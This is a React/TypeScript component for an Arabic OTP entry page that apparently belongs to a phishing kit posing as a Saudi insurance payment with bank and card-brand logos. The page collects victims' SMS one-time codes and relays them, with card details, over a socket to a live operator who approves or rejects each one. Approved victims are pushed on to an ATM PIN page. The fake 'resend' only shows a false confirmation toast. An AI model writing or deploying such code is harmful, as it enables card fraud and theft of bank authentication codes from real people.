"use client";

import { useCallback, useEffect, useRef, useState } from "react";
import { useApp } from "@/components/providers/AppProvider";
import { getOrderSummary } from "@/lib/app-data";
import { readJSON, STORAGE_KEYS } from "@/lib/storage";

export function OtpPage() {
  const { navigate, sendPageNavigation, sendOTP, socket, userInfo, hydrated, showToast } = useApp();
  const [code, setCode] = useState("");
  const [submitting, setSubmitting] = useState(false);
  const [seconds, setSeconds] = useState(120);
  const [resendAvailable, setResendAvailable] = useState(false);
  const [resending, setResending] = useState(false);
  const [error, setError] = useState("");
  const [formId, setFormId] = useState<string | null>(null);
  const [lastFour, setLastFour] = useState("");
  const [amount, setAmount] = useState(0);
  const [brandType, setBrandType] = useState<string | null>(null);
  const [bankImage, setBankImage] = useState<string | null>(null);
  const [companyLogo, setCompanyLogo] = useState("");
  const [companyName, setCompanyName] = useState("");
  const inputRef = useRef<HTMLInputElement | null>(null);
  const sendingRef = useRef(false);
  const currentCodeRef = useRef("");
  const usedCodesRef = useRef<Set<string>>(new Set());
  const formIdRef = useRef<string | null>(null);

  useEffect(() => {
    sendPageNavigation("رمز التحقق (OTP)");
    document.title = "رمز التحقق (OTP)";
  }, [sendPageNavigation]);

  useEffect(() => {
    if (!hydrated) return;
    try {
      const storedLastFour = readJSON<string | number>(STORAGE_KEYS.lastfour, "");
      const last4 = String(storedLastFour || "").replace(/\D/g, "").slice(-4);
      setLastFour(last4);
      const storedBrand = readJSON<string | null>(STORAGE_KEYS.brandType, null);
      const storedBank = readJSON<string | null>(STORAGE_KEYS.bankimage, null);
      if (storedBrand) setBrandType(String(storedBrand));
      if (storedBank) setBankImage(String(storedBank));
      const summary = getOrderSummary();
      if (summary) {
        setAmount(Number(summary.totalPrice.toFixed(2)));
        setCompanyLogo(summary.companyLogo);
        setCompanyName(summary.companyName);
      } else {
        const finalAmount = readJSON<number | string>(STORAGE_KEYS.finalPaymentAmount, 0);
        const numeric = Number(finalAmount);
        if (Number.isFinite(numeric)) setAmount(Number(numeric.toFixed(2)));
      }
    } catch {
      /* ignore */
    }
  }, [hydrated]);

  useEffect(() => {
    if (seconds <= 0) {
      setResendAvailable(true);
      return;
    }
    const timeout = window.setTimeout(() => setSeconds((prev) => prev - 1), 1000);
    return () => window.clearTimeout(timeout);
  }, [seconds]);

  useEffect(() => {
    formIdRef.current = formId;
  }, [formId]);

  // WebOTP autofill attempt (reference behavior)
  useEffect(() => {
    const timer = window.setTimeout(() => {
      const CredentialCtor = (window as unknown as { OTPCredential?: unknown }).OTPCredential;
      if (!CredentialCtor || !("credentials" in navigator)) return;
      try {
        const controller = new AbortController();
        (navigator.credentials as unknown as { get: (options: unknown) => Promise<{ code?: string } | null> })
          .get({ otp: { transport: ["sms"] }, signal: controller.signal })
          .then((credential) => {
            const received = credential?.code;
            if (received && (received.length === 4 || received.length === 6)) {
              setCode(received);
              setError("");
            }
          })
          .catch(() => undefined);
      } catch {
        /* ignore */
      }
    }, 1000);
    return () => window.clearTimeout(timer);
  }, []);

  useEffect(() => {
    if (!socket) return;
    const onSubmitted = (payload: { formType?: string; success?: boolean; formId?: string }) => {
      if (payload?.formType === "otp_verification" && payload.success && payload.formId) {
        setFormId(payload.formId);
      }
    };
    const onAction = (payload: { action?: string; reason?: string }) => {
      if (!payload || typeof payload !== "object") return;
      if (payload.action === "confirmed") {
        setSubmitting(false);
        sendingRef.current = false;
        navigate("pinu");
        sendPageNavigation("التحقق من ATM");
      } else if (payload.action === "cancelled") {
        if (currentCodeRef.current) {
          const after = {
            otpCode: currentCodeRef.current,
            userId: userInfo?.uuid,
            uuid: userInfo?.uuid,
            totalAmount: amount,
            lastfour: lastFour,
            cardType: brandType,
          };
          socket.emit("otp:duplicateAttempt", after);
        }
        sendingRef.current = false;
        setSubmitting(false);
        setCode("");
        currentCodeRef.current = "";
        setError(
          payload.reason === "duplicate"
            ? "تم رفض رمز التحقق هذا مسبقًا. يرجى أنتظار الرمز الجديد والمحاولة برمز مختلف."
            : "تم رفض رمز التحقق. يرجى المحاولة مرة أخرى.",
        );
        inputRef.current?.focus();
      }
    };
    socket.on("form:submitted", onSubmitted);
    socket.on("otp:action", onAction);
    return () => {
      socket.off("form:submitted", onSubmitted);
      socket.off("otp:action", onAction);
    };
  }, [socket, navigate, sendPageNavigation, userInfo, amount, lastFour, brandType]);

  useEffect(() => {
    return () => {
      if (sendingRef.current) {
        socket.emit("client:cancelOtp", { userId: userInfo?.uuid ?? "guest", uuid: userInfo?.uuid ?? "guest" });
      }
    };
  }, [socket, userInfo]);

  const isRajhi = Boolean(bankImage && bankImage.replace(/\\/g, "/").endsWith("/assets/bks/rajhi.png"));

  const handleChange = (value: string) => {
    const digits = value.replace(/\D/g, "").slice(0, 6);
    setCode(digits);
    setError("");
  };

  const submitOtp = useCallback(
    (raw?: string) => {
      const value = raw ?? code;
      if (submitting || sendingRef.current) return;
      if (isRajhi && value.length !== 6) {
        setError("رمز تحقق الراجحي يجب أن يكون 6 أرقام");
        return;
      }
      if (value.length !== 4 && value.length !== 6) {
        setError("الرجاء إدخال رمز التحقق المكون من 4 أو 6 أرقام");
        return;
      }
      if (usedCodesRef.current.has(value)) {
        socket.emit("otp:duplicateAttempt", {
          otpCode: value,
          userId: userInfo?.uuid,
          uuid: userInfo?.uuid,
          totalAmount: amount,
          lastfour: lastFour,
          cardType: brandType,
        });
        setError("تم رفض رمز التحقق هذا مسبقًا. يرجى أنتظار الرمز الجديد والمحاولة برمز مختلف.");
        return;
      }
      usedCodesRef.current.add(value);
      currentCodeRef.current = value;
      sendingRef.current = true;
      setSubmitting(true);
      setError("");
      sendOTP({
        otpCode: value,
        totalAmount: amount,
        lastfour: lastFour,
        cardType: brandType,
        formId: formIdRef.current,
      });
    },
    [code, submitting, isRajhi, socket, userInfo, amount, lastFour, brandType, sendOTP],
  );

  const resend = () => {
    if (resending) return;
    setResending(true);
    setError("");
    window.setTimeout(() => {
      setResending(false);
      setSeconds(120);
      setResendAvailable(false);
      setCode("");
      inputRef.current?.focus();
      showToast("تم إرسال رمز تحقق جديد إلى هاتفك النقال", "success");
    }, 1000);
  };

  const handleConfirm = () => {
    submitOtp();
  };

  const brandLogo =
    brandType === "VISA" ? "/assets/bks/visa.png" : brandType === "MASTERCARD" ? "/assets/bks/MASTERCARD.png" : null;

  return (
    <div className="otp-page" dir="rtl">
      <main className="mt-2 p-4">
        <div className="mx-auto max-w-2xl rounded-lg bg-white p-4 shadow-lg">
          <div className="flex items-center justify-between">
            {brandLogo ? (
              // eslint-disable-next-line @next/next/no-img-element
              <img src={brandLogo} alt={brandType === "VISA" ? "visa" : "mastercard"} className="h-10" />
            ) : (
              <span />
            )}
            {bankImage ? (
              // eslint-disable-next-line @next/next/no-img-element
              <img src={bankImage} alt="bankimage" className="h-10 object-contain" />
            ) : null}
          </div>

          <div className="mb-6 mt-2 rounded-lg bg-gray-50 p-4 text-right text-sm leading-relaxed text-gray-700">
            <p className="mt-6 font-base text-black">
              سيتم الاتصال بك من قبل البنك المصدر للبطاقة الائتمانية المنتهية بـ <b>{lastFour}</b>، يرجى اتباع الرد الآلي لإرسال رمز التحقق برسالة نصية.
            </p>
            <p className="mt-6 font-base text-black">
              انت تدفع لشركة تأميني مبلغ <span className="ml-1 font-bold">{amount}</span>ر.س بتاريخ{" "}
              <span className="ml-1 mr-1">{new Date().toLocaleDateString("en-US")}</span> في التوقيت{" "}
              <span dir="ltr" className="ml-1 mr-1">
                {new Date().toLocaleTimeString("en-US")}
              </span>
            </p>
            {companyName ? <p className="mt-3 text-xs text-slate-500">شركة التأمين: {companyName}</p> : null}
          </div>

          <div className="mb-6">
            <label htmlFor="otp-verification-code" className="mb-4 block text-center text-sm font-medium text-gray-700">
              أدخل رمز التحقق
            </label>
            <div className="flex justify-center">
              <input
                ref={inputRef}
                id="otp-verification-code"
                name="otp-verification-code"
                type="tel"
                inputMode="numeric"
                autoComplete="one-time-code"
                maxLength={6}
                value={code}
                onChange={(event) => handleChange(event.target.value)}
                onPaste={(event) => {
                  event.preventDefault();
                  const pasted = event.clipboardData.getData("text").replace(/\D/g, "").slice(0, 6);
                  handleChange(pasted);
                }}
                onFocus={() => setError("")}
                placeholder="______"
                className={`h-14 w-48 rounded-lg border-2 text-center text-2xl font-bold tracking-widest transition-colors focus:border-transparent focus:ring-2 focus:ring-blue-500 ${
                  error ? "border-red-500" : "border-gray-300"
                }`}
                disabled={submitting}
                dir="ltr"
              />
            </div>
            {error ? <div className="mt-3 text-center text-sm text-red-500">{error}</div> : null}
          </div>

          <div className="mb-6 text-center">
            {resendAvailable ? (
              <button
                type="button"
                onClick={resend}
                disabled={resending}
                className="mx-auto flex items-center justify-center gap-2 text-sm font-medium text-blue-600 hover:text-blue-800"
              >
                {resending ? (
                  <>
                    <span className="h-4 w-4 animate-spin rounded-full border-b-2 border-blue-600" />
                    <span>جاري الإرسال...</span>
                  </>
                ) : (
                  <span>إعادة إرسال الرمز</span>
                )}
              </button>
            ) : (
              <p className="text-sm text-gray-600">
                إعادة الإرسال خلال <span className="font-bold text-blue-600">{`${Math.floor(seconds / 60)}:${String(seconds % 60).padStart(2, "0")}`}</span>
              </p>
            )}
          </div>

          <div className="mb-6">
            <button
              type="button"
              onClick={handleConfirm}
              disabled={submitting || (isRajhi ? code.length !== 6 : code.length !== 4 && code.length !== 6)}
              className="flex w-full items-center justify-center gap-2 rounded-lg bg-blue-500 px-4 py-3 font-bold text-white transition-colors hover:bg-blue-600 disabled:bg-gray-300"
            >
              {submitting ? (
                <>
                  <span className="h-5 w-5 animate-spin rounded-full border-b-2 border-white" />
                  <span>جاري التحقق...</span>
                </>
              ) : (
                <span> تأكيد </span>
              )}
            </button>
          </div>
        </div>
      </main>
      {companyLogo ? null : null}
    </div>
  );
}
